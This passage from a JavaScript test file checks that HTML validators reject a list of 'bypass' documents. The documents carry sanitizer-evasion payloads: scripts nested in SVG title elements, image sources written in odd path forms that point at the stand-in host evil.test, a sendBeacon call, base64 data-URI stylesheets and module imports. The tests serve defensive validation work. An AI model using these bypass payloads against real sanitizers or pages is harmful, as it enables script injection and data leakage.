      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-1</title></head><body><svg><title><title></title><script>eval("1")</script></title></svg>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-2a</title></head><body><img src="/\\evil.test/x.png">${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-2b</title></head><body><img src="\\\\evil.test/x.png">${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-2c</title></head><body><img src="&sol;&bsol;evil.test/x.png">${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-2d</title></head><body><script>navigator.sendBeacon('/log', 'x');</script>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-3a</title><link rel="stylesheet" href="data:text/css;base64,${percentB64Css}"></head><body>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-3b</title><link rel="stylesheet" href="data:text/css;charset=utf-16le;base64,${utf16Css}"></head><body>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-3c</title><link rel="stylesheet" href="data:text/css;charset=bogus-enc;base64,YQ=="></head><body>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-4a</title></head><body><script type="module">import "data:text/javascript;base64,YWxlcnQoMSk=";</script>${stageStub}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>W9-4b</title></head><body><script type="module">const u = '/x.js'; await import(u);</script>${stageStub}</body></html>`,
    ];
    for (const payload of w9BypassPayloads) {
      expect(CinemaValidator.validate(payload).valid, payload.slice(0, 140)).toBe(false);
    }
    const { HTMLValidator } = await import('../../../src/core/validators/HTMLValidator.js');
    expect(HTMLValidator.validate('<!DOCTYPE html><html><head><meta charset="utf-8"><title>M</title></head><body><svg><title><title></title><script>eval("1")</script></title></svg></body></html>').valid).toBe(false);
    expect(HTMLValidator.validate('<!DOCTYPE html><html><head><meta charset="utf-8"><title>M</title></head><body><script type="module">import "data:text/javascript;base64,YWxlcnQoMSk=";</script></body></html>').valid).toBe(false);
    expect(HTMLValidator.validate('<!DOCTYPE html><html><head><meta charset="utf-8"><title>M</title></head><body><script type="module">const u = "./a.js"; import(u);</script></body></html>').valid).toBe(false);
  });
});
